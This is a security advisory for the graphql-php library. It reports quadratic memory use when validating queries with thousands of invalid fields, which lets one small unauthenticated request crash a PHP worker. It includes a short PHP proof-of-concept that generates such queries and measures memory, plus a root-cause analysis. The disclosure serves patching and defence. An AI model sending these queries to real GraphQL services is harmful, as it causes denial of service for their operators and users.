---
title: Quadratic memory use validating many invalid fields
summary: A 23 KB query full of made-up field names uses more than PHP's default 128 MB of memory, so one small request with no login ends in an out-of-memory crash.
ghsa: GHSA-x56v-c3qc-pvvr
repo: webonyx/graphql-php
severity: medium
cwes: [CWE-400]
ecosystem: packagist
packages:
  - { name: webonyx/graphql-php, affected: '< 15.44.0', patched: 15.44.0 }
fixes:
  - https://github.com/webonyx/graphql-php/commit/3b12e3f3867cf13da6bd62607b1dd6b3e16a9421
  - https://github.com/webonyx/graphql-php/commit/ab92182be0ef538c48d76186fb3f262b49f2cd63
  - https://github.com/webonyx/graphql-php/commit/f2335d8987e48bc4086de599e1bab3ea1f1748ae
  - https://github.com/webonyx/graphql-php/commit/066ccd209ee55ab209a9461deeeb347246ccecb1
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: spawnia, role: remediation_developer }
  - { login: spawnia, role: coordinator }
timeline:
  - { date: 2026-11-01, event: reported }
  - { date: 2026-12-02, event: triaged }
  - { date: 2026-12-02, event: patched }
  - { date: 2026-12-02, event: released, note: 15.44.0 }
  - { date: 2026-12-02, event: published }
links:
  - { label: 15.44.0 release notes, url: 'https://github.com/webonyx/graphql-php/releases/tag/v15.44.0' }
---

## Summary

A single query that lists many distinct invalid fields makes default document validation allocate memory that grows quadratically in the number of fields. A query of a few thousand bogus fields (around 23 KB of text) exhausts PHP's default 128 MB `memory_limit` and aborts the request with a fatal error, so one small unauthenticated request can take down a worker.

## Proof of concept

```php
<?php
require 'vendor/autoload.php';

use GraphQL\GraphQL;
use GraphQL\Type\Schema;
use GraphQL\Type\Definition\ObjectType;
use GraphQL\Type\Definition\Type;

$schema = new Schema(['query' => new ObjectType([
    'name' => 'Query',
    'fields' => ['ok' => ['type' => Type::string()]],
])]);

foreach ([2000, 4000, 8000] as $n) {
    $query = '{ ' . implode(' ', array_map(fn ($i) => "f{$i}", range(1, $n))) . ' }';
    GraphQL::executeQuery($schema, $query)->toArray();
    printf("%d invalid fields, %d byte query -> peak %d MiB\n", $n, strlen($query), memory_get_peak_usage(true) >> 20);
}
```

On published 15.39.0, peak memory is 70 / 274 / 860 MiB for 2000 / 4000 / 8000 fields, while the query text grows only linearly (11 / 23 / 47 KB). At the default 128 MB limit the 4000-field query already aborts with an out-of-memory fatal. The same query parses cheaply, and a same-size query of valid fields costs almost nothing.

The cost is in validation, not execution. Each invalid field makes `FieldsOnCorrectType` construct a `GraphQL\Error\Error`, which extends `\Exception` and so captures a backtrace. The validation visitor forwards every step with `...func_get_args()` (`Visitor::visitInParallel` and `visitWithTypeInfo`), so each backtrace holds on to the visitor arguments and, through them, the growing validation state. The memory kept alive across all those errors then grows quadratically.

## Impact

Unauthenticated denial of service: one modest request exhausts memory and kills the PHP process handling it.

One caveat on scope: running PHP with `zend.exception_ignore_args=On`, as the bundled php.ini-production does, drops the quadratic term and leaves memory growing linearly (about 38 MiB at 8000 fields). PHP's compiled default and php.ini-development leave it off, so the quadratic behaviour is what you get out of the box, and even with it on a proportionally larger query still exhausts memory.
